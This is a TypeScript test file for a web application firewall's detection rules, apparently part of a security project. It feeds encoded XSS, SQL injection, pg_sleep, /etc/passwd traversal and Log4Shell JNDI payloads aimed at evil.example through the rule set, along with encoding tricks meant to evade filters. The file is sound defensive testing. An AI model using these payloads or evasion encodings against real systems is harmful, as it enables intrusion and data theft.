import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import {
  compileRules,
  inspect,
  looksReDoSProne,
  normalize,
  validateRule,
  type Inspectable,
} from '../../src/sentinel/rules.js';

const core = JSON.parse(readFileSync(new URL('../../rules/core.json', import.meta.url), 'utf8'));
const rules = compileRules(core.rules.map(validateRule), 'core');

const req = (over: Partial<Inspectable>): Inspectable => ({
  path: '/rest/v1/items',
  query: '',
  body: '',
  headers: '',
  ua: 'Mozilla/5.0',
  auth: '',
  ...over,
});
const ids = (r: Inspectable) => inspect(rules, r).map((m) => m.ruleId);

test('every bundled rule is valid and unique', () => {
  const seen = new Set<string>();
  for (const r of core.rules) {
    assert.doesNotThrow(() => validateRule(r), r.id);
    assert.ok(!seen.has(r.id), `duplicate id ${r.id}`);
    seen.add(r.id);
    assert.ok(r.mitigation, `${r.id} needs a mitigation`);
  }
});

// The coverage corpus (rules/corpus.json): at least one real-world attack sample per rule. If a rule
// is edited and stops matching, this fails.
const corpus = JSON.parse(readFileSync(new URL('../../rules/corpus.json', import.meta.url), 'utf8'));
const sampleOf = (s: Record<string, string>): Partial<Inspectable> =>
  Object.fromEntries(Object.entries(s).filter(([k]) => k !== 'category' && k !== 'expect'));
const ATTACKS: Record<string, Partial<Inspectable>> = {};
for (const a of corpus.attacks) ATTACKS[a.expect] ??= sampleOf(a);

for (const rule of core.rules) {
  test(`rule ${rule.id} matches its attack sample`, () => {
    const sample = ATTACKS[rule.id];
    assert.ok(sample, `add an attack sample for ${rule.id} to ATTACKS`);
    assert.ok(ids(req(sample)).includes(rule.id), `${rule.id} did not match`);
  });
}

test('evasion tricks are normalized away', () => {
  assert.equal(normalize('%2527'), "'"); // double URL encoding
  assert.match(normalize('UN/**/ION SE/**/LECT'), /un ion se lect|union select/);
  assert.equal(normalize('＜ｓｃｒｉｐｔ＞'), '<script>'); // full-width unicode
  assert.equal(normalize('&#x3c;script&#62;'), '<script>'); // HTML entities
  assert.equal(normalize('\\u003cscript'), '<script');
  assert.ok(ids(req({ query: 'q=%253Cscript%253Ealert(1)' })).includes('xss-script'));
  assert.ok(ids(req({ query: "1'/**/UNION/**/SELECT/**/1" })).includes('sqli-union'));
});

test('one malformed percent sequence does not stop the rest of the field from being decoded', () => {
  assert.equal(normalize('pg%255Fsleep%25285%2529 %'), 'pg_sleep(5) %');
  assert.equal(normalize('%ff%2e%2e%2f'), '\u00ff../');
  // Each of these passed when an unrelated "%25" or "100%" stopped decoding.
  assert.ok(ids(req({ query: 'q\npg%255Fsleep%25285%2529\nz\n%25\n' })).length > 0);
  assert.ok(ids(req({ query: 'q\n%252e%252e%252fetc%252fpasswd\nz\n%25\n' })).length > 0);
  assert.ok(ids(req({ body: '{"a":"pg_sleep%2810%29","b":"100%"}' })).length > 0);
});

test('Log4Shell payloads in the User-Agent header are caught (the most common way they are sent)', () => {
  assert.ok(ids(req({ ua: '${jndi:ldap://evil.example/a}' })).includes('jndi-injection'));
  assert.ok(ids(req({ ua: '${${lower:j}ndi:ldap://evil.example/a}' })).includes('expr-lookup'));
  assert.deepEqual(
    ids(req({ ua: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15' })),
    [],
  );
});

// Realistic benign traffic must not trip blocking rules (score >= 5) — false positives lock out real users.
const BENIGN: Partial<Inspectable>[] = corpus.benign;

for (const [i, sample] of BENIGN.entries()) {
  test(`benign request #${i} is not blocked`, () => {
    const matches = inspect(rules, req(sample));
    const score = matches.reduce((n, m) => n + m.severity, 0);
    assert.ok(score < 5, `false positive (score ${score}): ${matches.map((m) => m.ruleId).join(', ')}`);
  });
}

test('ReDoS-prone patterns are rejected', () => {
  for (const p of ['(a+)+$', '(\\w*)*x', '(.*a){10}', '.*.*.*=']) assert.ok(looksReDoSProne(p), p);
  for (const p of ['\\bunion\\b', '(foo|bar)+', '[a-z]{1,40}']) assert.ok(!looksReDoSProne(p), p);
});

test('invalid rules are rejected with a reason', () => {
  const base = { id: 'ok-id', category: 'custom', severity: 3, targets: ['body'], pattern: 'x' };
  assert.doesNotThrow(() => validateRule(base));
  assert.throws(() => validateRule({ ...base, id: 'Bad Id' }), /bad id/);
  assert.throws(() => validateRule({ ...base, severity: 9 }), /severity/);
  assert.throws(() => validateRule({ ...base, targets: ['cookies'] }), /targets/);
  assert.throws(() => validateRule({ ...base, pattern: '(' }), /compile/);
});

test('inspection input is capped, so huge bodies cannot stall the server', () => {
  const huge = 'a'.repeat(5_000_000) + '<script>';
  const start = performance.now();
  inspect(rules, req({ body: huge }));
  assert.ok(performance.now() - start < 1000);
});

test('the whole coverage corpus: every attack detected by an enforced rule, no benign request blocked', async () => {
  const { runCoverage } = await import('../../src/sentinel/coverage.js');
  const r = runCoverage(rules, () => 'enforce', 5);
  assert.deepEqual(r.missed, []);
  assert.deepEqual(r.false_positives, []);
  assert.equal(r.detection_rate, 100);
  // A rule in observe mode or switched off opens a gap that coverage reports.
  const gap = runCoverage(
    rules,
    (id) => (id === 'probe-paths' ? 'observe' : id === 'scanner-ua' ? 'off' : 'enforce'),
    5,
  );
  assert.deepEqual(
    gap.missed.map((m) => [m.expected_rule, m.observed_only]),
    [
      ['scanner-ua', false],
      ['probe-paths', true],
    ],
  );
});
